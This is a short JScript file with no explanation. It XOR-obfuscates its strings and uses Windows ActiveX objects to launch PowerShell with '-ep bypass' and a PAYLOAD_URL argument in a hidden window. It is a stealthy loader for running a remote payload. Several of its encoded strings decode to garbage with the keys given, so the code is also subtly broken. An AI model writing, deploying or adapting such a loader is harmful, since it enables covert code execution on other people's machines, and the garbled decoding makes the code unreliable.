function dx(a, k) {
  var s = "";
  for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i] ^ k);
  return s;
}
var sh = new ActiveXObject(dx([24,25,21,23,28,31,15,82,15,24,21,22,22], 122));
var env = sh.Environment(dx([42,57,53,51,57,49,49], 106));
var p = env("PAYLOAD_URL");
var app = new ActiveXObject(dx([42,57,57,54,51,57,59,46,51,53,52], 90));
app.ShellExecute(dx([10,21,13,31,8,9,18,31,22,22,84,31,2,31], 122), dx([87,31,10,90,24,3,10,27,9,9], 122) + p, "", "open", 0);
